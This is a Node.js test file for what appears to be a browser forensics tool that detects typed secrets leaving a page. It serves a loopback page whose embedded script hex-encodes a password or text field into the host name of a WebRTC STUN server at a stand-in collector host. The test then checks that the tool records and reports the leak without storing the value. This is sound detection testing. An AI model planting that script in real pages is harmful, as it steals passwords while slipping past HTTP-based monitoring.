'use strict';
require('./safe-port'); // a random port Chromium refuses (net::ERR_UNSAFE_PORT) is asked again
// Typed text in the host name of a WebRTC STUN server: when the field is filled, a script creates RTCPeerConnection with
// iceServers [{ urls: 'stun:<hex of the value>.collector.test:3478' }] and starts gathering. No HTTP request is made for it. Recorded
// twice: a password field (matched live, in memory: the finding withholds the host and names the scheme) and an ordinary text field
// (matched from the journal, reported under the site collector.test as one peer connection). The cases verify. Loopback only.
const assert = require('node:assert'); const { verifyCase } = require('../lib/case-verifier');
const http = require('http'); const { spawn } = require('child_process'); const fs = require('fs'); const path = require('path'); const zlib = require('zlib');
const NL = String.fromCharCode(10); const TYPED = 'Fwr.Test.q7k2@example.invalid'; const HEX = Buffer.from(TYPED).toString('hex');
const root = path.join(__dirname, '..'); const bin = path.join(root, 'node_modules', 'electron', 'dist', process.platform === 'win32' ? 'electron.exe' : process.platform === 'darwin' ? 'Electron.app/Contents/MacOS/Electron' : 'electron');
function record(kind) {
  return new Promise((resolve, reject) => {
    const field = kind === 'password' ? '<input type="password" id="f" name="pw" autocomplete="current-password">' : '<input type="text" id="f" name="note" autocomplete="off">';
    const PAGE = '<!doctype html><html><body><form>' + field + '</form><script>' + [
      'var sent = false;',
      'function hex(s) { var b = new TextEncoder().encode(s); var o = ""; for (var i = 0; i < b.length; i++) o += (b[i] < 16 ? "0" : "") + b[i].toString(16); return o; }',
      'document.getElementById("f").addEventListener("input", function (e) { var v = e.target.value; if (sent || v.length < ' + TYPED.length + ') return; sent = true;',
      '  var pc = new RTCPeerConnection({ iceServers: [{ urls: "stun:" + hex(v) + ".collector.test:3478" }] }); pc.createDataChannel("x"); pc.createOffer().then(function (o) { return pc.setLocalDescription(o); }); });'].join(NL) + '</script></body></html>';
    const srv = http.createServer((q, s) => { if (q.url === '/') { s.setHeader('content-type', 'text/html'); return s.end(PAGE); } s.end(''); });
    srv.listen(0, '127.0.0.1', () => {
      const env = { ...process.env, FWR_LURE: JSON.stringify({ id: 'stun-exfil-' + kind, url: 'http://127.0.0.1:' + srv.address().port + '/' }), FWR_LURE_NO_CLICK: '1', FWR_LURE_AFTER_TYPE_MS: '4000', FWR_LURE_TYPE: TYPED, FWR_LURE_TYPE_FIELD: kind };
      const child = spawn(bin, [path.join(root, 'tools', 'live-lure-run.js')], { env, cwd: root }); let log = ''; child.stdout.on('data', (d) => { log += d; }); child.stderr.on('data', (d) => { log += d; });
      child.on('exit', (code) => { srv.close(); const m = log.match(/"case_id":"(CASE-[^"]+)"/); if (code !== 0 || !m) return reject(new Error(kind + ': exit ' + code + ' ' + log.slice(-1500))); resolve({ dir: path.join(root, 'test-artifacts', 'live-cases', m[1]), id: m[1] }); });
    });
  });
}
(async () => {
  const dirs = []; try {
    const M = require('../lib/case-model'); const out = {};
    for (const kind of ['password', 'text']) {
      const r = await record(kind); dirs.push(r.dir);
      const lines = zlib.gunzipSync(fs.readFileSync(path.join(r.dir, 'events.ndjson.gz'))).toString().split(NL).filter(Boolean); const ev = lines.map(JSON.parse);
      const pc = ev.find((e) => e.type === 'main-world-hook-event' && e.hook_event_name === 'webrtc-peer-connection'); assert.ok(pc && JSON.stringify(pc.hook_data.ice_servers).includes(HEX + '.collector.test'), kind + ': the peer connection is journaled with the server address as given');
      assert.ok(!ev.some((e) => e.type === 'network-request' && /collector[.]test/.test(e.url || '')), kind + ': no HTTP request was made for the STUN server');
      const model = M.buildCaseModel({ manifest: { case_id: r.id }, events: ev, artifacts: [] }); const obs = M.deriveObservations(model, ev);
      if (kind === 'password') {
        const f = ev.filter((e) => e.type === 'typed-secret-sent'); assert.ok(f.length === 1 && f[0].where === 'in a host-name label of a WebRTC STUN server address' && f[0].encoding === 'hex' && f[0].whole_value && f[0].url === 'stun:[host withheld]' && f[0].host === 'collector.test' && f[0].ref_event_id === pc.event_id, 'password finding: ' + JSON.stringify(f.map((e) => [e.where, e.encoding, e.url, e.host])));
        for (const l of lines.filter((x) => x.includes('"typed-secret-sent"'))) assert.ok(!l.includes(HEX.slice(0, 16)) && !l.includes('q7k2'), 'the finding holds no form of the value');
        const o = obs.find((x) => x.id === 'typed-secret-sent-while-typing'); assert.ok(o && /1 of 1 peer connection[(]s[)] carried the whole text, hex/.test(o.detail) && /no HTTP request is made for an ICE server/.test(o.detail), 'password observation: ' + (o && o.detail));
        out.password = f[0].encoding;
      } else {
        const t = M.deriveCaptureChannels(model, ev).typed_while_typing.find((x) => /WebRTC STUN server address/.test(x.where)); assert.ok(t && t.host === 'collector.test' && t.count === 1, 'text: ' + JSON.stringify(t));
        const o = obs.find((x) => x.id === 'typed-text-sent-while-typing'); assert.ok(o && /^Text typed into "note" was sent to collector[.]test/.test(o.title) && /^1 peer connection[(]s[)] a script created/.test(o.detail), 'text observation: ' + (o && o.title + ' | ' + o.detail));
        out.text = t.encoding;
      }
      const v = await verifyCase(r.dir); assert.equal(v.valid, true, kind + ': the case verifies');
    }
    console.log(JSON.stringify({ ok: true, test: 'typed text in a WebRTC STUN server host name', ...out }));
  } catch (e) { console.error(e); process.exitCode = 1; } finally { if (!process.env.FWR_KEEP_LIVE_CASE) for (const d of dirs) for (const p of [d, d + '.webcase.zip', d + '.webcase.zip.sha256']) fs.rmSync(p, { recursive: true, force: true }); }
})();
